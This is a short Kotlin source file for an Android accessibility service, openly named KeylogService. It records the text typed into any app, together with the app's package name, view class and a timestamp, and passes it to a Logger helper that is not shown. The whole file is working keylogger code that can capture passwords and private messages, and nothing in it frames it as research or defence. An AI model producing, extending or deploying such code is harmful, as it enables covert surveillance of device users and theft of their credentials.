package com.local.keylog

import android.accessibilityservice.AccessibilityService
import android.view.accessibility.AccessibilityEvent
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale

class KeylogService : AccessibilityService() {

    private val stamp = SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US)

    override fun onServiceConnected() {
        super.onServiceConnected()
        Logger.append(this, "=== service connected ===")
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (event == null) return
        if (event.eventType != AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) return

        val text = event.text?.joinToString("").orEmpty()
        if (text.isEmpty()) return

        val pkg = event.packageName?.toString().orEmpty()
        val view = event.className?.toString()?.substringAfterLast('.').orEmpty()

        Logger.append(this, "${stamp.format(Date())} | $pkg | $view | $text")
    }

    override fun onInterrupt() {}
}
